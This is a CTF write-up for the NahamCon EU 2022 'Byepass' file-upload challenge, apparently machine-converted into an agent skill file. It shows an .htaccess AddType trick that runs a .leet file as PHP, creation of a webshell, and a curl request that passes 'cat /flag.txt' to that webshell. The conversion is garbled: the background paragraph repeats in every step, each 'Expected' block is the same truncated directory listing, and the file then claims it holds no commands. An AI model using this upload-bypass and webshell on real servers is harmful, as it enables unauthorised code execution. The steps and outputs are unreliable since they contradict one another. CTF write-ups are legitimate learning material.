---
id: challenge-byepass-858fa9
name: Byepass
description: Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆ Challenge difficulty: Medium
category: web
triggers: [byepass, file_upload, nahamcon eu ctf 2022]
tools: [curl, file, dig]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-380db3a75ce7
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Byepass

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-380db3a75ce7.json` (`TECH-9EAD4FB8EE2F91B1`)
**Source validation:** `imported`

## When to use

- Byepass
- file_upload
- NahamCon EU CTF 2022

## Steps

### 1. Background

Author: @JohnHammond#6971 Help yourself Say Goodbye to days gone by with our easy online service! Upload your photos to capture the memory, cherish them with friends and family, and savor the time we have together! Retrieve the flag out of the root of the filesystem /flag.txt. Press the Start button on the top-right to begin this challenge. Connect with: http://challenge.nahamcon.com:30983 Attachments:

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass] └─# file byepass.7z byepass.7z: 7-zip archive data, version 0.4

### 2. Find The Flag

Let's extract all the files in side 7zip: Home page: /save_memories.php: Looks like we can upload a file to the server! Let's dig deeper into the source code: Let's break it down! After upload a file, it checks: If it's empty, uploadOk set to 0 If the extension is in the blacklist, uploadOk set to 0 If the file size is greater than 500000, uploadOk set to 0 Then, if uploadOk is 1, do: Move the uploaded file to the destination, which is /var/www/html/uploads/ Armed with above information, we can Documented artifact: ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass] └─# echo "AddType application/x-httpd-php .leet" > .htaccess

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass] └─# 7z e byepass.7z [...] ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass] └─# ls -lah total 3.0M drwxr-xr-x 6 root root 4.0K Dec 16 22:55 . drwxr-xr-x 3 root root 4.0K Dec 16 22:54 .. -rw-r--r-- 1 root root 535K Mar 23 2022 01.jpg -rw-r--r-- 1 root root 247K Mar 23 2022 02.jpg -rw-r--r-- 1 root root 523K Mar 23 2022 03.jpg drwx------ 2 root root 4.0K Dec 10 15:47 assets -rw-r--r-- 1 nam nam 1.4M Dec 16 22:54 byepass.7z drwx-----

### 3. Find The Flag (command 2)

Let's extract all the files in side 7zip: Home page: /save_memories.php: Looks like we can upload a file to the server! Let's dig deeper into the source code: Let's break it down! After upload a file, it checks: If it's empty, uploadOk set to 0 If the extension is in the blacklist, uploadOk set to 0 If the file size is greater than 500000, uploadOk set to 0 Then, if uploadOk is 1, do: Move the uploaded file to the destination, which is /var/www/html/uploads/ Armed with above information, we can Documented artifact: ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass] └─# echo '' > webshell.leet

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass] └─# 7z e byepass.7z [...] ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass] └─# ls -lah total 3.0M drwxr-xr-x 6 root root 4.0K Dec 16 22:55 . drwxr-xr-x 3 root root 4.0K Dec 16 22:54 .. -rw-r--r-- 1 root root 535K Mar 23 2022 01.jpg -rw-r--r-- 1 root root 247K Mar 23 2022 02.jpg -rw-r--r-- 1 root root 523K Mar 23 2022 03.jpg drwx------ 2 root root 4.0K Dec 10 15:47 assets -rw-r--r-- 1 nam nam 1.4M Dec 16 22:54 byepass.7z drwx-----

### 4. Find The Flag (command 3)

Let's extract all the files in side 7zip: Home page: /save_memories.php: Looks like we can upload a file to the server! Let's dig deeper into the source code: Let's break it down! After upload a file, it checks: If it's empty, uploadOk set to 0 If the extension is in the blacklist, uploadOk set to 0 If the file size is greater than 500000, uploadOk set to 0 Then, if uploadOk is 1, do: Move the uploaded file to the destination, which is /var/www/html/uploads/ Armed with above information, we can Documented artifact: ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass] └─# curl http://challenge.nahamcon.com:31150/webshell.leet --get --data-urlencode "cmd=cat /flag.txt" <REDACTED_FLAG>

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass] └─# 7z e byepass.7z [...] ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass] └─# ls -lah total 3.0M drwxr-xr-x 6 root root 4.0K Dec 16 22:55 . drwxr-xr-x 3 root root 4.0K Dec 16 22:54 .. -rw-r--r-- 1 root root 535K Mar 23 2022 01.jpg -rw-r--r-- 1 root root 247K Mar 23 2022 02.jpg -rw-r--r-- 1 root root 523K Mar 23 2022 03.jpg drwx------ 2 root root 4.0K Dec 10 15:47 assets -rw-r--r-- 1 nam nam 1.4M Dec 16 22:54 byepass.7z drwx-----

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
